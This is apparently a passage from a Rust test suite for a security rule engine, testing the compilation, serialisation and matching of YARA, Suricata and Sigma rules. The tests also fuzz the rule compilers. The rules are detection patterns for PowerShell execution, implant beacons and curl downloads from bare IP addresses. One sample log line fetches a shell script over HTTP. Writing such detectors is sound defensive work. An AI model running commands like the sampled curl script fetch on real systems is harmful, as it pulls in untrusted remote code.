    meta:
        mitre = "T1059.001"
        severity = "critical"
    strings:
        $w = "PowerShell" wide nocase
        $h = { DE AD ?? BE EF }
    condition:
        any of them
}
"#;
        let sur = r#"
alert tcp any any -> any any (msg:"PCRE Beacon"; content:"User-Agent:"; nocase; pcre:"/beacon_[0-9]{1,3}|implant_\d+/i"; sid:3001;)
"#;
        let sig = r#"
title: Sigma Regex Exec
id: SIG-RE-1
level: high
detection:
    selection:
        CommandLine|re: "curl\s+https?://[0-9]+\."
    condition: all of selection
"#;
        let mut pack = RulePack::compile_yara(yar).unwrap();
        pack.extend(RulePack::compile_suricata(sur).unwrap());
        pack.extend(RulePack::compile_sigma(sig).unwrap());

        let reloaded = RulePack::from_bytes(&pack.to_bytes()).unwrap();
        assert_eq!(reloaded, pack);

        // UTF-16LE "powershell" + wildcard hex
        let utf16_ps: Vec<u8> = b"pOwErShElL".iter().flat_map(|&b| [b, 0]).collect();
        let mut bhits = Vec::new();
        reloaded.scan_bytes(&utf16_ps, &mut bhits);
        assert_eq!(bhits.len(), 1);

        bhits.clear();
        reloaded.scan_bytes(b"\xde\xad\x42\xbe\xef", &mut bhits);
        assert_eq!(bhits.len(), 1);

        // Suricata nocase + pcre
        let mut phits = Vec::new();
        reloaded.scan_payload(b"user-agent: IMPLANT_42", &mut phits);
        assert_eq!(phits.len(), 1);

        // Sigma regex
        let mut lhits = Vec::new();
        reloaded.scan_log_line("exec: curl  http://192.168.1.10/x.sh", &mut lhits);
        assert_eq!(lhits.len(), 1);
    }

    #[test]
    fn test_fuzz_rule_compilers_and_shrl_deserializer_2000() {
        let mut rng: u64 = 0xdead_beef_1337_cafe;
        for _ in 0..2000 {
            rng ^= rng << 13;
            rng ^= rng >> 7;
            rng ^= rng << 17;
            let len = (rng as usize) % 192;
            let mut raw = vec![0u8; len];
            for b in &mut raw {
                rng ^= rng << 13;
                rng ^= rng >> 7;
                rng ^= rng << 17;
                *b = rng as u8;
            }
            let _ = RulePack::from_bytes(&raw);
            let s = String::from_utf8_lossy(&raw);
            let _ = RulePack::compile_yara(&s);
            let _ = RulePack::compile_sigma(&s);
            let _ = RulePack::compile_suricata(&s);
        }
    }
}
